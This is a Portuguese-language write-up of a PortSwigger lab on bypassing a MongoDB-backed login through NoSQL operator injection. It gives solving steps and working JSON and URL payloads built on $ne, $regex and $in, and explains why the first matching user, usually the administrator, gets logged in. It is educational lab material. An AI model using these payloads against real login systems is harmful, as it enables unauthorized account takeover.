# Lab 02 — Exploiting NoSQL Operator Injection to Bypass Authentication

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-bypass-authentication  
**Categoria:** NoSQL Injection

## Objetivo
Fazer login como administrador injetando operadores MongoDB no campo de credenciais, sem conhecer a senha real.

## Vulnerabilidade
O endpoint de login recebe JSON e constrói uma query MongoDB diretamente com os valores fornecidos. A query é algo como `db.users.find({username: INPUT_USERNAME, password: INPUT_PASSWORD})`. Como o MongoDB aceita objetos como valores de comparação (com operadores como `$ne`, `$regex`, `$in`), o atacante pode substituir os valores string por objetos que sempre avaliam como verdadeiro, bypassando a autenticação.

## Passos paraResolver
1. Faça login com `wiener:peter` e capture a requisição `POST /login`.
2. Observe que o body é JSON:
   ```json
   {"username":"wiener","password":"peter"}
   ```
3. Envie para o Repeater. Modifique os campos com operadores.
4. Verifique o login bem-sucedido (redirect 302 ou resposta com token).
5. Acesse o painel administrativo e delete `carlos`.

## Payload / Script

**Bypass com `$ne` (Not Equal) — loga como primeiro usuário:**
```json
{"username": {"$ne": "invalid"}, "password": {"$ne": "invalid"}}
```

**Bypass direcionado ao administrador via regex:**
```json
{"username": {"$regex": "admin.*"}, "password": {"$ne": ""}}
```

**Bypass com `$in` — testar múltiplos usernames:**
```json
{"username": {"$in": ["admin", "administrator", "superadmin", "root"]}, "password": {"$ne": ""}}
```

**Via URL (se o login for via GET com parâmetros):**
```
/login?username[$ne]=invalid&password[$ne]=invalid
```

## Por que funciona
O MongoDB constrói queries como objetos JSON internamente. Quando o servidor insere diretamente o objeto recebido do cliente na query:
```javascript
db.users.find({
  username: {"$ne": "invalid"},
  password: {"$ne": "invalid"}
})
```
O operador `$ne` instrui o MongoDB a retornar documentos onde `username` NÃO é `"invalid"` E `password` NÃO é `"invalid"`. Como todos os usuários reais têm usernames e senhas diferentes de `"invalid"`, todos os usuários casam com essa condição. O MongoDB retorna o primeiro documento encontrado — geralmente o administrador (ID menor, criado primeiro). O servidor interpreta o retorno como login bem-sucedido e cria a sessão para esse usuário.
